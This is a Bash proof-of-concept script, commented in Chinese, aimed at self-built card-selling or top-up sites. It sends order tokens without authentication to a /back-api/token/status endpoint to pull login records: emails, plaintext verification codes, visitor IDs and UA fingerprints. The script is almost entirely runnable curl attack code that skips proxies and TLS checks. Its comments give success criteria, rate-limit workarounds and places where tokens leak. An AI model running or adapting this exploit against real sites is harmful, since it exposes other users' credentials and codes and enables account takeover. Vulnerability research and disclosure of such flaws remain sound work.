#!/usr/bin/env bash
# 自研发卡/代充站：POST /back-api/token/status 订单 token 零鉴权读取
#   回吐 = 该订单全部成功登录记录（共享账号邮箱 / 明文验证码 / visitorId / UA 指纹）
# 用法: bash back-api-token-status-zeroauth.sh <HOST> <32位hex订单token>
# 注意: 必须直连（--noproxy '*'）。目标常有 IPv6 AAAA，走平台 mitm 代理会得到 000/空回等假阴性。
set -u
H="${1:?host, 例如 www.example.com}"
T="${2:?32 位 hex 订单 token}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

echo '=== [1] 主判据：零 Cookie / 零认证头，凭订单 token 读单 ==='
curl -sS -k --noproxy '*' -A "$UA" -m 20 \
  -w '\n[http=%{http_code} size=%{size_download}]\n' \
  -X POST "https://$H/back-api/token/status" \
  -H 'Content-Type: application/json' \
  --data "{\"token\":\"$T\"}"

echo
echo '=== [2] 交叉复现：换第二枚独立 token（人工替换 T2 后再跑一次）==='
# T2='<另一枚32位hex>'
# curl -sS -k --noproxy '*' -A "$UA" -m 20 -w '\n[http=%{http_code} size=%{size_download}]\n' \
#   -X POST "https://$H/back-api/token/status" -H 'Content-Type: application/json' \
#   --data "{\"token\":\"$T2\"}"

echo
echo '=== [3] 阴性对照（必做）：全 0 伪 token ==='
echo '    期望: data=null, code=604, message=查询链接错误，请联系管理员, success=false'
curl -sS -k --noproxy '*' -A "$UA" -m 20 \
  -w '\n[http=%{http_code} size=%{size_download}]\n' \
  -X POST "https://$H/back-api/token/status" \
  -H 'Content-Type: application/json' \
  --data '{"token":"00000000000000000000000000000000"}'

# ---------------------------------------------------------------------------
# 判据
#   命中 = HTTP 200 + data.successLogs[] 非空，元素形如
#          {id, token, email, userAgent, successTime, verificationCode, platform, visitorId}
#          其中 verificationCode 为 6 位明文数字（不是掩码、不是哈希）
#   伪 token = 200 + size≈92 + {"data":null,"code":604,...}  → 服务端按 token 查库
#
# 回包字段结构（仅结构）
#   data.{token, createTime, forbidden, usageCount, expireTime, expireDays, limitCount,
#         lastRequestTime, banTime, banReason, batch, remainingCount, status}
#   data.successLogs[] = {id, token, email, userAgent, successTime, verificationCode, platform, visitorId}
#   data.statistics = {totalSuccessCount, recentSuccessCount, uniqueUserAgentCount,
#                      uniqueVisitorIdCount, lastSuccessTime, uniqueEmailCount,
#                      visitorInfoList[]{visitorId, usageCount, firstUsedTime, lastUsedTime}}
#
# 失败常见原因
#   code=604                  → token 不存在 / 已过期清理（不是接口没洞）
#   403 / 429                 → CDN、Cloudflare 或网关限速
#   http=000 / 空回 / TLS EOF → 走了代理，或 IPv6 选路问题；改 -4 或 --interface 指定源地址
#
# 局限
#   token 为 32 位 hex，不可枚举；获取途径只能是订单交付物本身（自建单即可拿自己的）
#   或泄露面（分享链接、客服记录、日志、Referer、订单邮件）。
# ---------------------------------------------------------------------------